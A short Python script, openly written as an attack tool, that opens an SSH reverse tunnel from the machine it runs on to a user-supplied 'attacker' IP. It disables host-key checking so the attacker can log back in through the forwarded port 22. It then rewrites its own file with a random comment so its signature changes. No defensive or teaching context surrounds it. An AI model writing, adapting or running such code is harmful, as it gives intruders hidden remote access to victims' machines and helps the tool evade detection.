import subprocess
import random
import os

def reverse_ssh(attacker_ip, attacker_port, username="user"):
    """Establishes an SSH reverse shell."""
    try:
        command = [
            "ssh",
            "-o", "StrictHostKeyChecking=no",  # Avoid prompting for host key
            "-R", f"{attacker_port}:localhost:22",
            f"{username}@{attacker_ip}",
            "-N"  # Do not execute a remote command
        ]
        print(f"Attempting reverse SSH to {username}@{attacker_ip}:{attacker_port}...")
        subprocess.run(command, check=True)
        print("Reverse SSH connection established (though no shell is opened directly).")
        print("On the attacker machine, you can SSH to localhost on port", attacker_port, "to connect back.")
        print("Example: ssh -p", attacker_port, "localhost")
    except subprocess.CalledProcessError as e:
        print(f"Error establishing reverse SSH: {e}")
    except FileNotFoundError:
        print("Error: The 'ssh' command was not found. Ensure SSH is installed.")

def generate_random_comment():
    """Generates a random comment string."""
    comment_length = random.randint(10, 50)
    random_chars = [random.choice('abcdefghijklmnopqrstuvwxyz0123456789 ') for _ in range(comment_length)]
    return "# " + "".join(random_chars)

def self_modify():
    """Modifies the script by adding a random comment at the beginning."""
    script_path = os.path.abspath(__file__)
    try:
        with open(script_path, 'r') as f:
            lines = f.readlines()

        random_comment = generate_random_comment()
        lines.insert(0, random_comment + '\n')

        with open(script_path, 'w') as f:
            f.writelines(lines)

        print("Script self-modified.")
    except Exception as e:
        print(f"Error during self-modification: {e}")

if __name__ == "__main__":
    attacker_ip = input("Enter the attacker's IP address: ")
    attacker_port = input("Enter the attacker's listening port: ")

    reverse_ssh(attacker_ip, int(attacker_port))
    self_modify()